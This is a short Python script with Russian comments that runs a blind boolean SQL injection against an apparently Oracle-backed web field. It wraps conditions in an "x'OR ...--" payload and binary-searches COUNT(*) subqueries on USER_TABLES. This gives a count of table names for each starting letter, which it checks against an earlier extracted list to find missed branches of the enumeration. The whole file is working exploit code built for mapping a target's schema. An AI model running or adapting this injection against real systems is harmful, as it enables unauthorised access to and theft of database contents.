"""Сверка полноты перечисления: сколько таблиц приходится на каждую букву.

Перебор префиксов даёт список имён. Сверка идёт по словарю: для каждой
первой буквы снимается точный счётчик имён в диапазоне. Расхождение
показывает, какие ветви обхода были потеряны.

    python3 table_letter_counts.py
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from fast import truth  # noqa: E402

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100
DATA = '/vercel/share/v0-project/data/grp'
ALPHABET = list('0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_')


def check(cond, tries=4):
    """Проба с повтором: оборванный запрос не должен читаться как ложь."""
    if len(PREFIX + cond + SUFFIX) > LIMIT:
        raise ValueError('условие не помещается в лимит поля (%d B)' % len(PREFIX + cond + SUFFIX))
    for _ in range(tries):
        value = truth(cond, anchored=False)
        if value is not None:
            return value
        time.sleep(0.4)
    raise RuntimeError('проба без ответа: %s' % cond[:60])


def count_between(low, high, upper=200):
    base = "(SELECT COUNT(*) FROM USER_TABLES WHERE TABLE_NAME BETWEEN '%s' AND '%s')" % (low, high)
    lo, hi = 0, upper
    while lo < hi:
        mid = (lo + hi) // 2
        cond = '%s BETWEEN 0 AND %d' % (base, mid)
        if len(PREFIX + cond + SUFFIX) > LIMIT:
            hi = mid - 1
            continue
        if check(cond):
            hi = mid
        else:
            lo = mid + 1
    return lo


def main():
    state = json.load(open(os.path.join(DATA, 'schema_tables.json'), encoding='utf-8'))
    found = state['tables']

    def one(ch):
        try:
            return ch, count_between(ch, chr(ord(ch) + 1))
        except Exception as exc:  # noqa: BLE001
            print('  %s: ошибка %s' % (ch, str(exc)[:70]), flush=True)
            return ch, None

    with ThreadPoolExecutor(max_workers=4) as pool:
        results = list(pool.map(one, ALPHABET))

    total = 0
    print('буква  в словаре  перечислено')
    for ch, count in results:
        if count is None:
            continue
        have = len([name for name in found if name.startswith(ch)])
        total += count
        flag = '' if count == have else '  <-- расхождение'
        print('  %s        %3d        %3d%s' % (ch, count, have, flag), flush=True)

    print('всего в словаре: %d, перечислено: %d' % (total, len(found)))


if __name__ == '__main__':
    main()
